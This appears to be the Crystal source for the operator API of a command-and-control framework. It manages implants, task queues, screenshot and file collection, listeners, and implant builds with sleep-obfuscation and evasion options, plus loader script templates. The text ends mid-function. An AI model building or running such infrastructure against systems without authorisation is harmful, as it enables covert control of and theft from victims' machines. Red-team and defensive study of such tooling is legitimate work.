require "base64"
require "json"
require "log"
require "./models"
require "./db"
require "./settings"
require "./hub"
require "./builder"
require "./webhook"
require "./bind_addresses"
require "./listener_manager"
require "./payload_hosting"
require "./bof_info"
require "./dotnet_info"

module Halite
  # The transport-agnostic operator API (docs/protocol.md "Operator API"):
  # one definition of every /api/v1 operation, each returning an APIResult
  # (the status the Kemal layer would send plus the JSON body). Two
  # transports share these operations:
  #
  #   - the REST routes (routes.cr), which add the HTTP concerns (body
  #     parsing, the 404 stash for Kemal's custom error handler, binary
  #     streaming for the /download endpoints), and
  #   - the MCP endpoint (mcp_tools.cr), which maps them 1:1 onto tools.
  #
  # Keeping a single copy means the two surfaces cannot drift: identical
  # validation, identical side effects (hub broadcasts, listener socket
  # sync, build queueing, webhook delivery) and identical response shapes.
  #
  # Operations never touch an HTTP context: reads take plain filters,
  # writes take the JSON body exactly as the REST endpoint would have
  # received it, so both layers feed them the same values.

  # The outcome of one API operation. *body* is the JSON document both
  # transports render verbatim ({"error": ...} on failures, the resource
  # envelope on success).
  record APIResult, status : Int32, body : JSON::Any

  # Every list endpoint's row cap. The limit is operator-supplied (REST
  # query parameter / MCP argument), so it is clamped before it reaches
  # the store: a negative or huge limit would otherwise hit SQL
  # LIMIT ? directly (SQLite treats LIMIT -1 as UNLIMITED, loading whole
  # tables — tasks, loops, events, downloads, payloads, inline
  # screenshots — into memory).
  MAX_LIST_LIMIT = 1000

  # ------------------------------------------------------------- result helpers

  # Builds an APIResult from a JSON::Builder block — the same shapes the
  # Kemal routes wrote directly before the split. The document is parsed
  # back so both transports can render it.
  private def self.api_result(status : Int32 = 200, &) : APIResult
    io = IO::Memory.new
    JSON.build(io) { |b| yield b }
    APIResult.new(status, JSON.parse(io.to_s))
  end

  private def self.api_error(status : Int32, message : String) : APIResult
    api_result(status) { |b| b.object { b.field "error", message } }
  end

  # Sanitizes an operator-chosen payload file name: strips path components
  # and disallowed characters (the name rides in a Content-Disposition
  # header), falling back to *fallback* when nothing usable remains.
  def self.sanitize_payload_name(name : String, fallback : String) : String
    cleaned = File.basename(name).gsub(/[^A-Za-z0-9._-]/, "")
    cleaned = cleaned[0, 128] if cleaned.size > 128
    cleaned.empty? ? fallback : cleaned
  end

  # Announces a freshly created task on the event hub (the task/loop
  # creation operations and the TimeLoop scheduler share it).
  private def self.broadcast_task_created(task : Task)
    hub.broadcast do |b|
      b.object do
        b.field "type", "task_created"
        b.field "task" { task.to_json(b) }
      end
    end
  end

  # Listener record plus its live socket status from the ListenerManager.
  # The runtime fields are appended through the block so the object isn't
  # nested (Listener#to_json writes the surrounding braces itself).
  private def self.listener_json(b, listener : Listener)
    listener.to_json(b) do
      b.field "listening", listener_manager.listening?(listener.id)
      b.field "bind_error", listener_manager.bind_error(listener.id)
    end
  end

  # ------------------------------------------------------------------- agents

  def self.list_agents : APIResult
    api_result do |b|
      b.object do
        b.field "agents" do
          b.array do
            store.list_agents.each { |agent| agent.to_json(b) }
          end
        end
      end
    end
  end

  # No manual agent creation: agents appear when an implant first checks
  # in with a server-built payload (register_from_payload).
  def self.get_agent(id : String) : APIResult
    agent = store.agent(id)
    return api_error(404, "agent not found") unless agent

    tasks = store.tasks_for_agent(id, limit: 20)
    api_result do |b|
      b.object do
        b.field "agent" { agent.to_json(b, include_key: true) }
        b.field "recent_tasks" do
          b.array do
            tasks.each { |task| task.to_json(b) }
          end
        end
      end
    end
  end

  # Persistent per-agent session state (docs/protocol.md "Session state"):
  # the console transcript, the newest `ps` snapshot, every enum_dir
  # listing (oldest first — the client replays them in order so newer
  # data wins) and the working directory.
  def self.get_agent_session(id : String) : APIResult
    session = store.session(id)
    return api_error(404, "agent not found") unless session
    api_result { |b| session.to_json(b) }
  end

  def self.update_agent(id : String, body : JSON::Any) : APIResult
    name = body["name"]?.try &.as_s?
    notes = body["notes"]?.try &.as_s?
    tags = body["tags"]?.try &.as_s?
    sleep_sec = body["sleep"]?.try &.as_i?.try &.to_i
    jitter_pct = body["jitter"]?.try &.as_i?.try &.to_i
    status = body["status"]?.try &.as_s?

    if status && !{"active", "killed"}.includes?(status)
      return api_error(400, "status must be active or killed")
    end
    if sleep_sec && sleep_sec <= 0
      return api_error(400, "sleep must be positive")
    end
    if jitter_pct && !(0..100).includes?(jitter_pct)
      return api_error(400, "jitter must be 0-100")
    end

    agent = store.update_agent(id, name: name, notes: notes, tags: tags,
      sleep_sec: sleep_sec, jitter_pct: jitter_pct, status: status)
    return api_error(404, "agent not found") unless agent

    hub.broadcast do |b|
      b.object do
        b.field "type", "agent_updated"
        b.field "agent" { agent.to_json(b) }
      end
    end
    api_result do |b|
      b.object do
        b.field "agent" { agent.to_json(b, include_key: true) }
      end
    end
  end

  def self.delete_agent(id : String) : APIResult
    # Payload records outlive their agent (agent_id is SET NULL by the
    # foreign key) — the build history and artifacts stay downloadable.
    return api_error(404, "agent not found") unless store.delete_agent(id)
    hub.broadcast do |b|
      b.object do
        b.field "type", "agent_deleted"
        b.field "agent_id", id
      end
    end
    api_result { |b| b.object { b.field "ok", true } }
  end

  # -------------------------------------------------------------------- tasks

  def self.list_agent_tasks(agent_id : String, status : String? = nil, limit : Int32 = 100) : APIResult
    limit = limit.clamp(1, MAX_LIST_LIMIT)
    tasks = store.tasks_for_agent(agent_id, limit: limit, status: status)
    api_result do |b|
      b.object do
        b.field "tasks" do
          b.array do
            tasks.each { |task| task.to_json(b) }
          end
        end
      end
    end
  end

  def self.create_agent_task(agent_id : String, body : JSON::Any) : APIResult
    type = body["type"]?.try &.as_s?
    if type.nil? || type.empty?
      return api_error(400, "type is required")
    end
    unless TASK_TYPES.includes?(type)
      return api_error(400, "unknown task type: #{type}")
    end
    args = body["args"]? || JSON::Any.new({} of String => JSON::Any)
    unless args.as_h?
      return api_error(400, "args must be a JSON object")
    end
    # Validate the task's args now (per-type rules in
    # validate_task_args) so a bad task fails with a 400 instead of
    # being dispatched and failing on the implant. Args are stored
    # unchanged; blob sources are resolved at dispatch time (wire.cr
    # task_record).
    if (err = validate_task_args(type, args))
      return api_error(400, err)
    end

    task = store.create_task(agent_id, type, args)
    return api_error(404, "agent not found") unless task

    broadcast_task_created(task)
    api_result(201) do |b|
      b.object do
        b.field "task" { task.to_json(b) }
      end
    end
  end

  def self.list_tasks(agent_id : String? = nil, status : String? = nil, limit : Int32 = 100) : APIResult
    limit = limit.clamp(1, MAX_LIST_LIMIT)
    tasks = store.list_tasks(agent_id: agent_id, status: status, limit: limit)
    api_result do |b|
      b.object do
        b.field "tasks" do
          b.array do
            tasks.each { |task| task.to_json(b) }
          end
        end
      end
    end
  end

  def self.get_task(id : Int64?) : APIResult
    task = id ? store.task(id) : nil
    return api_error(404, "task not found") unless task

    result = store.result_for_task(task.id)
    api_result do |b|
      b.object do
        b.field "task" { task.to_json(b) }
        if result
          b.field "result" { result.to_json(b) }
        else
          b.field("result") { b.null }
        end
      end
    end
  end

  # ------------------------------------------------------------------- loops

  # TimeLoops (docs/protocol.md "TimeLoop"): start a repeated command.
  # Body: {type, args?, count, interval_sec?} — the inner task is
  # validated exactly like a direct task (validate_task_args). The first
  # iteration is enqueued immediately (and broadcast like any REST-
  # created task); the scheduler fiber (loop_scheduler.cr) enqueues the
  # rest at the fixed interval_sec cadence. interval_sec 0 queues every
  # iteration at once (they then drain at the normal <=16-per-check-in
  # rate).
  MAX_LOOP_COUNT        = 10_000_i64
  MAX_LOOP_INTERVAL_SEC = 7_i64 * 24 * 3600

  def self.create_loop(agent_id : String, body : JSON::Any) : APIResult
    type = body["type"]?.try &.as_s?
    if type.nil? || type.empty?
      return api_error(400, "type is required")
    end
    unless TASK_TYPES.includes?(type)
      return api_error(400, "unknown task type: #{type}")
    end
    args = body["args"]? || JSON::Any.new({} of String => JSON::Any)
    unless args.as_h?
      return api_error(400, "args must be a JSON object")
    end
    if (err = validate_task_args(type, args))
      return api_error(400, err)
    end

    count = body["count"]?.try &.as_i?
    if count.nil? || count < 1
      return api_error(400, "count is required (>= 1)")
    end
    if count > MAX_LOOP_COUNT
      return api_error(400, "count too large (max #{MAX_LOOP_COUNT})")
    end
    interval = 0_i64
    if (v = body["interval_sec"]?)
      iv = v.as_i?
      return api_error(400, "interval_sec must be an integer") unless iv
      interval = iv.to_i64
      if interval < 0 || interval > MAX_LOOP_INTERVAL_SEC
        return api_error(400, "interval_sec must be between 0 and #{MAX_LOOP_INTERVAL_SEC}")
      end
    end

    loop_row = store.create_loop(agent_id, type, args, count.to_i64, interval)
    return api_error(404, "agent not found") unless loop_row

    # First iteration now, the rest on the scheduler's cadence. Re-read
    # the row afterwards so the response reflects the enqueued iteration.
    store.tick_loop(loop_row.id).each { |task| broadcast_task_created(task) }
    loop_row = store.loop_row(loop_row.id) || loop_row

    api_result(201) do |b|
      b.object do
        b.field "loop" { loop_row.to_json(b) }
      end
    end
  end

  def self.list_loops(agent_id : String? = nil, status : String? = nil, limit : Int32 = 100) : APIResult
    limit = limit.clamp(1, MAX_LIST_LIMIT)
    loops = store.list_loops(agent_id: agent_id, status: status, limit: limit)
    api_result do |b|
      b.object do
        b.field "loops" do
          b.array do
            loops.each { |loop_row| loop_row.to_json(b) }
          end
        end
      end
    end
  end

  # Stops an active loop: no further iterations are enqueued. Iterations
  # already enqueued stay in the task queue and still run (they are
  # ordinary task rows by then).
  def self.delete_loop(id : Int64?) : APIResult
    loop_row = id ? store.stop_loop(id) : nil
    return api_error(404, "loop not found") unless loop_row

    api_result do |b|
      b.object do
        b.field "loop" { loop_row.to_json(b) }
      end
    end
  end

  # ------------------------------------------------- screenshots / downloads

  # Screenshots gallery: every completed screenshot task for one agent,
  # newest first, with the capture (base64) inline. One request feeds the
  # client's Screenshots tab — no per-task fetches.
  def self.list_screenshots(agent_id : String?, limit : Int32 = 200) : APIResult
    return api_error(400, "agent_id is required") unless agent_id
    limit = limit.clamp(1, MAX_LIST_LIMIT)
    shots = store.list_screenshots(agent_id, limit)
    api_result do |b|
      b.object do
        b.field "screenshots" do
          b.array do
            shots.each do |shot|
              b.object do
                b.field "task_id", shot.task_id
                b.field "agent_id", shot.agent_id
                b.field "created_at", shot.created_at
                b.field "completed_at", shot.completed_at
                b.field "data_b64", shot.data_b64
              end
            end
          end
        end
      end
    end
  end

  # Files pulled from implants with the `download` task (docs/protocol.md
  # "Downloads"). The list carries metadata only — raw bytes ride the
  # wire result (task_results.data_b64) until the downloads row records
  # them; the REST layer streams them via /download.
  def self.list_downloads(agent_id : String?, limit : Int32 = 200) : APIResult
    return api_error(400, "agent_id is required") unless agent_id
    limit = limit.clamp(1, MAX_LIST_LIMIT)
    api_result do |b|
      b.object do
        b.field "downloads" do
          b.array do
            store.list_downloads(agent_id, limit).each { |download| download.to_json(b) }
          end
        end
      end
    end
  end

  def self.get_download(id : Int64?) : APIResult
    download = id ? store.download(id) : nil
    return api_error(404, "download not found") unless download

    api_result do |b|
      b.object do
        b.field "download" { download.to_json(b) }
      end
    end
  end

  # ---------------------------------------------------------------- listeners

  def self.list_listeners : APIResult
    api_result do |b|
      b.object do
        b.field "listeners" do
          b.array do
            store.list_listeners.each { |listener| listener_json(b, listener) }
          end
        end
      end
    end
  end

  def self.get_listener(id : String) : APIResult
    listener = store.listener(id)
    return api_error(404, "listener not found") unless listener

    api_result do |b|
      b.object do
        b.field "listener" { listener_json(b, listener) }
      end
    end
  end

  def self.create_listener(body : JSON::Any) : APIResult
    name = body["name"]?.try &.as_s?
    if name.nil? || name.strip.empty?
      return api_error(400, "name is required")
    end
    name = name.strip

    kind = body["kind"]?.try &.as_s? || "http"
    unless {"http", "tcp", "dns", "doh", "smb"}.includes?(kind)
      return api_error(400, "kind must be http, tcp, dns, doh or smb")
    end

    # Socket transports retain the legacy host/port contract. SMB is a
    # named-pipe carrier: host/port are only legacy metadata, default to an
    # empty endpoint, and are never used to bind a socket.
    host = ""
    port = 0
    pipe_path : String? = nil
    if kind == "smb"
      raw_pipe = body["pipe_path"]?.try &.as_s?
      return api_error(400, "smb listeners require a pipe_path") unless raw_pipe
      unless SMB.valid_pipe_path?(raw_pipe)
        return api_error(400, "pipe_path must be \\\\.\\pipe\\name or \\\\host\\pipe\\name")
      end
      pipe_path = raw_pipe
      host = ""
      if (value = body["host"]?) && !value.raw.nil?
        supplied_host = value.as_s?
        return api_error(400, "host must be a string") unless supplied_host
        host = supplied_host.strip
        unless host.matches?(/^[A-Za-z0-9._:\[\]-]+$/)
          return api_error(400, "host may only contain letters, digits, dot, colon, bracket, dash, underscore")
        end
      end
      if (value = body["port"]?) && !value.raw.nil?
        supplied_port = value.as_i64?
        unless supplied_port && supplied_port >= 1 && supplied_port <= 65535
          return api_error(400, "port must be 1-65535")
        end
        port = supplied_port.to_i
      end
    else
      if (value = body["pipe_path"]?) && !value.raw.nil?
        return api_error(400, "pipe_path is only valid for smb listeners")
      end
      host = body["host"]?.try &.as_s?
      if host.nil? || host.strip.empty?
        return api_error(400, "host is required")
      end
      host = host.strip
      unless host.matches?(/^[A-Za-z0-9._:\[\]-]+$/)
        return api_error(400, "host may only contain letters, digits, dot, colon, bracket, dash, underscore")
      end

      port = body["port"]?.try &.as_i?.try &.to_i
      if port.nil? || port <= 0 || port > 65535
        return api_error(400, "port must be 1-65535")
      end
    end

    sleep_sec = body["sleep"]?.try &.as_i?.try &.to_i || 30
    return api_error(400, "sleep must be positive") unless sleep_sec > 0

    jitter_pct = body["jitter"]?.try &.as_i?.try &.to_i || 20
    unless (0..100).includes?(jitter_pct)
      return api_error(400, "jitter must be 0-100")
    end

    notes = body["notes"]?.try &.as_s? || ""

    # The enabled kill switch at creation (docs/protocol.md): absent/null
    # defaults to true; a present non-boolean is a 400 (the PATCH route
    # enforces the same strictness). The row AND the socket honour it —
    # a disabled listener stays unbound until toggled on. NB: test the
    # raw type — `enabled: false` makes `as_bool?` succeed with a FALSY
    # value, so `||`-style guards would reject the legitimate false.
    enabled : Bool = true
    if (v = body["enabled"]?) && !v.raw.nil?
      unless v.raw.is_a?(Bool)
        return api_error(400, "enabled must be a boolean")
      end
      enabled = v.as_bool
    end

    domain = body["domain"]?.try &.as_s?
    domain = domain.strip if domain
    domain = nil if domain.try &.empty?
    if domain && !domain.matches?(/^[A-Za-z0-9.-]+$/)
      return api_error(400, "domain may only contain letters, digits, dot and dash")
    end
    if domain && domain.size > 127
      return api_error(400, "domain too long (max 127 characters)")
    end
    if kind == "dns" && domain.nil?
      return api_error(400, "dns listeners require a domain")
    end
    if kind == "doh" && domain.nil?
      return api_error(400, "doh listeners require a domain")
    end

    # TLS certificate attachment (docs/protocol.md "HTTPS listeners").
    # kind "doh" carries cert/key PATHS for an https:// doh_url (both
    # required). kind "http" serves HTTPS on its listener socket the same
    # way — or generates a self-signed pair on the spot (tls_generate),
    # whose PEMs land under Config#tls_dir and are stored on the row like
    # any operator-supplied pair. Every other kind rejects all three
    # fields (the smb branch above rejects pipe_path the same way).
    doh_url : String? = nil
    tls_cert : String? = nil
    tls_key : String? = nil
    tls_generate = false
    if (v = body["tls_generate"]?) && !v.raw.nil?
      unless v.raw.is_a?(Bool)
        return api_error(400, "tls_generate must be a boolean")
      end
      tls_generate = v.as_bool
    end
    if kind == "doh"
      raw_url = body["doh_url"]?.try &.as_s?
      raw_url = nil if raw_url.try &.strip.empty?
      if raw_url && (err = Halite::DoH.validate_url(raw_url))
        return api_error(400, err)
      end

      tls_cert = body["tls_cert"]?.try &.as_s?
      tls_cert = tls_cert.try &.strip
      tls_cert = nil if tls_cert.try &.empty?
      tls_key = body["tls_key"]?.try &.as_s?
      tls_key = tls_key.try &.strip
      tls_key = nil if tls_key.try &.empty?
      if (tls_cert || tls_key) && !(tls_cert && tls_key)
        return api_error(400, "tls_cert and tls_key must be given together")
      end
      if raw_url && Halite::DoH.https?(raw_url) && !(tls_cert && tls_key)
        return api_error(400, "https doh_url requires tls_cert and tls_key")
      end
      if (tls_cert || tls_key) && (tls_cert.not_nil!.size > 4096 || tls_key.not_nil!.size > 4096)
        return api_error(400, "tls_cert/tls_key too long (max 4096 characters)")
      end
      if tls_generate
        return api_error(400, "tls_generate is only valid for http listeners")
      end
      # Fail at creation, not at bind time: the paths must exist and the
      # key must match the certificate (a mismatch would otherwise only
      # surface as a per-connection handshake failure).
      if tls_cert && tls_key && (err = Halite::Tls.validate_pair(tls_cert.not_nil!, tls_key.not_nil!))
        return api_error(400, err)
      end

      doh_url = Halite::DoH.resolve_url(raw_url, host, port)
    elsif kind == "http"
      if (value = body["doh_url"]?) && !value.raw.nil?
        return api_error(400, "doh_url is only valid for doh listeners")
      end
      tls_cert = body["tls_cert"]?.try &.as_s?
      tls_cert = tls_cert.try &.strip
      tls_cert = nil if tls_cert.try &.empty?
      tls_key = body["tls_key"]?.try &.as_s?
      tls_key = tls_key.try &.strip
      tls_key = nil if tls_key.try &.empty?
      if (tls_cert || tls_key) && !(tls_cert && tls_key)
        return api_error(400, "tls_cert and tls_key must be given together")
      end
      if (tls_cert || tls_key) && (tls_cert.not_nil!.size > 4096 || tls_key.not_nil!.size > 4096)
        return api_error(400, "tls_cert/tls_key too long (max 4096 characters)")
      end
      if tls_generate && (tls_cert || tls_key)
        return api_error(400, "tls_generate and tls_cert/tls_key are mutually exclusive")
      end
      if tls_generate
        # Mint the self-signed pair now; the paths land on the row like an
        # operator-supplied pair (the bind path only ever sees paths).
        begin
          pair = Halite::Tls.generate(host, config.tls_dir)
        rescue ex
          return api_error(500, "certificate generation failed: #{ex.message}")
        end
        tls_cert = pair.cert
        tls_key = pair.key
      elsif tls_cert && tls_key
        if (err = Halite::Tls.validate_pair(tls_cert.not_nil!, tls_key.not_nil!))
          return api_error(400, err)
        end
      end
    else
      if (value = body["doh_url"]?) && !value.raw.nil?
        return api_error(400, "doh_url is only valid for doh listeners")
      end
      ["tls_cert", "tls_key"].each do |field|
        if (value = body[field]?) && !value.raw.nil?
          return api_error(400, "#{field} is only valid for http or doh listeners")
        end
      end
      if (value = body["tls_generate"]?) && !value.raw.nil?
        return api_error(400, "tls_generate is only valid for http listeners")
      end
    end

    # Malleable profile (object, a JSON string, or null/absent). NULL == the
    # default wire. Profile.parse normalizes (mapping shorthand + tag keys),
    # validates (enums/charsets/slot grammar) and mints a crypt key when the
    # crypt block is enabled without one; the normalized JSON is stored.
    profile_value = body["profile"]?
    profile_json : String? = nil
    if profile_value && !profile_value.raw.nil?
      begin
        profile_json = Profile.parse(profile_value, kind).to_json
      rescue ex : ArgumentError
        return api_error(400, ex.message.not_nil!)
      end
    end

    listener =
      begin
        store.create_listener(name, host, port, sleep_sec, jitter_pct, notes,
          enabled: enabled, kind: kind, domain: domain, profile: profile_json,
          pipe_path: pipe_path, doh_url: doh_url, tls_cert: tls_cert,
          tls_key: tls_key)
      rescue ex : SQLite3::Exception
        # A constraint violation is the duplicate-name guard; anything
        # else (disk full, busy, corruption) is a real error and
        # propagates as a 500 instead of being mislabeled a duplicate.
        raise ex unless ex.code == LibSQLite3::Code::CONSTRAINT.value
        return api_error(409, "listener name already exists")
      end
    # Bind the socket now; failures are recorded, not fatal (the row stays
    # so the operator can fix the port and toggle the listener).
    listener_manager.sync(listener)
    hub.broadcast do |b|
      b.object do
        b.field "type", "listener_created"
        b.field "listener" { listener.to_json(b) }
      end
    end
    api_result(201) do |b|
      b.object do
        b.field "listener" { listener_json(b, listener) }
      end
    end
  end

  # Listeners are immutable after creation (docs/protocol.md "Malleable
  # profiles"): a listener's wire shape can never change underneath running
  # implants, so iterating on a shape means creating a new listener. The ONLY
  # mutable field is the enabled kill switch — any other field in the PATCH
  # body is a 400 ("delete and recreate"). Store#update_listener keeps its
  # full signature for the config-file seed path (server.cr), which re-applies
  # endpoint fields onto a stored row.
  def self.update_listener(id : String, body : JSON::Any) : APIResult
    old = store.listener(id)
    return api_error(404, "listener not found") unless old

    h = body.as_h? || return api_error(400, "invalid JSON body")
    unless h.keys.all? { |key| key == "enabled" }
      return api_error(400, "listener fields are immutable; delete and recreate")
    end
    enabled = h["enabled"]?.try &.as_bool?
    return api_error(400, "enabled must be a boolean") if enabled.nil?

    updated = store.update_listener(id, enabled: enabled)
    return api_error(404, "listener not found") unless updated

    # The kill switch is the only field that can move; toggling it rebinds the
    # socket (disable closes it, enable re-binds). The handlers also re-read
    # `enabled` per request/exchange, so this is belt-and-suspenders.
    listener_manager.sync(updated) if updated.enabled != old.enabled

    hub.broadcast do |b|
      b.object do
        b.field "type", "listener_updated"
        b.field "listener" { updated.to_json(b) }
      end
    end
    api_result do |b|
      b.object do
        b.field "listener" { listener_json(b, updated) }
      end
    end
  end

  def self.delete_listener(id : String) : APIResult
    # Close the socket first; agent/payload attribution is nulled by the
    # rows' ON DELETE SET NULL foreign keys.
    listener_manager.stop(id)
    removed = store.listener(id)
    return api_error(404, "listener not found") unless store.delete_listener(id)
    # A generated certificate pair dies with its listener — but only the
    # files under the tls dir (an operator-supplied path stays put).
    if removed
      Halite::Tls.remove_generated(removed.tls_cert, removed.tls_key, config.tls_dir)
    end

    hub.broadcast do |b|
      b.object do
        b.field "type", "listener_deleted"
        b.field "listener_id", id
      end
    end
    api_result { |b| b.object { b.field "ok", true } }
  end

  # -------------------------------------------------------- bind addresses

  # The server-provided bind-address list (docs/protocol.md "Bind
  # addresses"): the addresses the server can offer for binds. The
  # configured group is fed here in a fixed order — the main bind, then
  # every listener row's host (Store#list_listeners orders by name, so the
  # group is deterministic), then the hosting bind (the settings row once
  # it is seeded, the config seed before that — same resolution as
  # get_hosting). Ordering, normalization and deduplication live in
  # BindAddresses; this operation only assembles the group and renders the
  # envelope.
  def self.list_bind_addresses : APIResult
    hosting = settings.hosting || default_hosting
    configured = [config.bind]
    configured.concat(store.list_listeners.reject { |listener| listener.kind == "smb" }.map(&.host))
    configured << hosting.bind
    addresses = Halite::BindAddresses.assemble(
      Halite::BindAddresses.local_ip_literals, configured)
    api_result do |b|
      b.object do
        b.field "addresses" do
          b.array do
            addresses.each { |address| b.scalar(address) }
          end
        end
      end
    end
  end

  # ---------------------------------------------------------------- payloads

  # One-shot payload generation (the listener-first flow): queues the
  # build in a single call. NO agent is created — the binary bakes only
  # the listener endpoint, beacon timing and its own payload id, and the
  # agent record appears when an implant first checks in with that id
  # (see register_from_payload). Host/port are snapshotted from the
  # listener onto the payload row; sleep/jitter may be overridden per
  # build.
  def self.create_payload(listener_id : String, body : JSON::Any) : APIResult
    listener = store.listener(listener_id)
    return api_error(404, "listener not found") unless listener
    return api_error(409, "listener disabled") unless listener.enabled
    if listener.kind == "smb" && listener.profile
      return api_error(400, "smb listeners do not support profiles or crypt")
    end

    if config.implant_dir.empty?
      return api_error(503,
        "payload builds disabled: set HALITE_IMPLANT_DIR (or --implant-dir) to the implant source tree")
    end
    unless File.directory?(config.implant_dir)
      return api_error(400, "implant tree not found at #{config.implant_dir} (HALITE_IMPLANT_DIR)")
    end

    artifact = body["artifact"]?.try &.as_s? || "exe"
    return api_error(400, "artifact must be exe or bin") unless {"exe", "bin"}.includes?(artifact)

    arch = body["arch"]?.try &.as_s? || "x64"
    return api_error(400, "arch must be x64 or x86") unless {"x64", "x86"}.includes?(arch)
    # The PIC blob is hand-rolled x64 assembly assumptions (PEB walk,
    # export hashing); x86 lands with the same work if ever needed.
    return api_error(400, "bin artifacts are x64-only") if artifact == "bin" && arch != "x64"

    sleep_sec = body["sleep"]?.try &.as_i?.try &.to_i || listener.sleep
    return api_error(400, "sleep must be positive") unless sleep_sec > 0

    jitter_pct = body["jitter"]?.try &.as_i?.try &.to_i || listener.jitter
    unless (0..100).includes?(jitter_pct)
      return api_error(400, "jitter must be 0-100")
    end

    payload_name = body["name"]?.try &.as_s?
    # Artifact and default filename extension coincide (exe/bin).
    default_name = "geode.#{artifact}"
    payload_name = payload_name ? sanitize_payload_name(payload_name, default_name) : default_name

    # Debug builds bake -DHALITE_DEBUG in: the implant logs a detail line
    # per protocol step to stderr. Off by default.
    debug = body["debug"]?.try &.as_bool? || false

    # Optional kill date (ISO YYYY-MM-DD, year 2000-2100): validated here
    # so a bad date is a 400 before anything persists. The builder converts
    # it to UTC-midnight epoch seconds and bakes -DHALITE_KILL_EPOCH into
    # the implant, which exits cleanly on/after it. Blank/absent = none.
    kill_date = body["kill_date"]?.try &.as_s?.try &.strip
    begin
      parse_kill_date(kill_date)
    rescue ex : ArgumentError
      return api_error(400, ex.message.not_nil!)
    end
    kill_date = nil if kill_date == ""

    # Sleep obfuscation (implant/src/sleep.h): the wait primitive and the
    # in-memory mask axis, both baked in as -D defines. The ROP techniques
    # (ekko/zilean/foliage) are x64-only; an x86 build silently degrades to
    # the masked win32 wait implant-side, so both axes validate freely.
    sleep_tech = body["sleep_tech"]?.try &.as_s? || "win32"
    unless {"win32", "nt", "sys", "ekko", "zilean", "foliage"}.includes?(sleep_tech)
      return api_error(400, "sleep_tech must be win32, nt, sys, ekko, zilean or foliage")
    end
    sleep_mask = body["sleep_mask"]?.try &.as_s? || "none"
    unless {"none", "xor", "rc4", "aes", "chacha20", "salsa20"}.includes?(sleep_mask)
      return api_error(400,
        "sleep_mask must be none, xor, rc4, aes, chacha20 or salsa20")
    end

    # Per-build profile override: the payload snapshots its listener's
    # malleable profile by default, but a build may carry a DIFFERENT
    # profile (object, or a JSON string — same acceptance as the listener
    # route) so one listener can serve several wire shapes across builds.
    # Absent/null inherits the listener's profile.
    profile_json : String? = nil
    if (profile_value = body["profile"]?) && !profile_value.raw.nil?
      begin
        profile_json = Profile.parse(profile_value, listener.kind).to_json
      rescue ex : ArgumentError
        return api_error(400, ex.message.not_nil!)
      end
    else
      profile_json = listener.kind == "smb" ? nil : listener.profile.try &.to_json
    end

    # The payload snapshots its listener's transport (and DNS zone, and
    # the doh listener's advertised URL, and whether an http listener
    # served HTTPS), so later listener changes do not rewrite build
    # history (the profile is immutable anyway, but the snapshot keeps the
    # build reproducible even if the row is deleted later). The TLS
    # cert/key paths themselves stay server-side: only the boolean flag
    # is baked in (as -DHALITE_HTTPS).
    payload = store.create_payload(artifact, arch, listener.host, listener.port,
      sleep_sec, jitter_pct, payload_name, listener.id,
      transport: listener.kind, dns_domain: listener.domain,
      doh_url: listener.doh_url, debug: debug,
      kill_date: kill_date, sleep_tech: sleep_tech, sleep_mask: sleep_mask,
      profile: profile_json, pipe_path: listener.pipe_path,
      tls: listener.https?)

    hub.broadcast do |b|
      b.object do
        b.field "type", "payload_created"
        b.field "payload" { payload.to_json(b) }
      end
    end

    builder.start(payload)
    api_result(202) do |b|
      b.object do
        b.field "payload" { payload.to_json(b) }
      end
    end
  end

  def self.list_payloads(agent_id : String? = nil, limit : Int32 = 100) : APIResult
    limit = limit.clamp(1, MAX_LIST_LIMIT)
    api_result do |b|
      b.object do
        b.field "payloads" do
          b.array do
            store.list_payloads(agent_id: agent_id, limit: limit).each { |payload| payload.to_json(b) }
          end
        end
      end
    end
  end

  def self.get_payload(id : Int64?) : APIResult
    payload = id ? store.payload(id) : nil
    return api_error(404, "payload not found") unless payload

    api_result do |b|
      b.object do
        b.field "payload" { payload.to_json(b) }
      end
    end
  end

  def self.delete_payload(id : Int64?) : APIResult
    payload = id ? store.delete_payload(id) : nil
    return api_error(404, "payload not found") unless payload

    builder.remove_files(payload.id)
    hub.broadcast do |b|
      b.object do
        b.field "type", "payload_deleted"
        b.field "payload_id", payload.id
      end
    end
    api_result { |b| b.object { b.field "ok", true } }
  end

  # ----------------------------------------------------------------- loaders

  # Editable loader templates (docs/protocol.md "Loaders"): Crinja/Jinja
  # text rendered around a bin payload at download/hosting time. Templates
  # are capped at 1 MiB like BOF objects; kind is the target script
  # extension and rides the rendered download's file name.

  LOADERS_MAX_BYTES = 1_i64 * 1024 * 1024

  # Kind/extension token: lowercase alnum, so it is safe in a file name.
  # Any text loader (ps1/hta/vba/...) works without a code change.
  LOADER_KIND_RE = /\A[a-z0-9]{1,10}\z/

  private def self.validate_loader_fields(name : String, kind : String, body : String) : String?
    return "name is required" if name.strip.empty?
    return "kind is required" if kind.empty?
    return "kind must be 1-10 lowercase letters/digits" unless LOADER_KIND_RE.matches?(kind)
    return "body is required" if body.empty?
    if body.bytesize.to_i64 > LOADERS_MAX_BYTES
      return "template too large (#{body.bytesize} > #{LOADERS_MAX_BYTES})"
    end
    nil
  end

  def self.list_loaders : APIResult
    api_result do |b|
      b.object do
        b.field "loaders" do
          b.array do
            store.list_loaders.each { |loader| loader.to_json(b) }
          end
        end
      end
    end
  end

  def self.create_loader(body : JSON::Any) : APIResult
    name = body["name"]?.try &.as_s? || ""
    kind = body["kind"]?.try &.as_s? || ""
    template = body["body"]?.try &.as_s? || ""
    if (err = validate_loader_fields(name, kind, template))
      return api_error(400, err)
    end
    loader =
      begin
        store.create_loader(name.strip, kind, template)
      rescue ex : SQLite3::Exception
        raise ex unless ex.code == LibSQLite3::Code::CONSTRAINT.value
        return api_error(409, "loader name already exists")
      end
    api_result(201) do |b|
      b.object do
        b.field "loader" { loader.to_json_with_body(b) }
      end
    end
  end

  def self.get_loader(id : Int64?) : APIResult
    loader = id ? store.loader(id) : nil
    return api_error(404, "loader not found") unless loader
    api_result do |b|
      b.object do
        b.field "loader" { loader.to_json_with_body(b) }
      end
    end
  end

  def self.update_loader(id : Int64?, body : JSON::Any) : APIResult
    loader = id ? store.loader(id) : nil
    return api_error(404, "loader not found") unless loader
    name = body["name"]?.try &.as_s? || loader.name
    kind = body["kind"]?.try &.as_s? || loader.kind
    template = body["body"]?.try &.as_s? || loader.body
    if (err = validate_loader_fields(name, kind, template))
      return api_error(400, err)
    end
    updated =
      begin
        store.update_loader(loader.id, name.strip, kind, template)
      rescue ex : SQLite3::Exception
        raise ex unless ex.code == LibSQLite3::Code::CONSTRAINT.value
        return api_error(409, "loader name already exists")
      end
    api_result do |b|
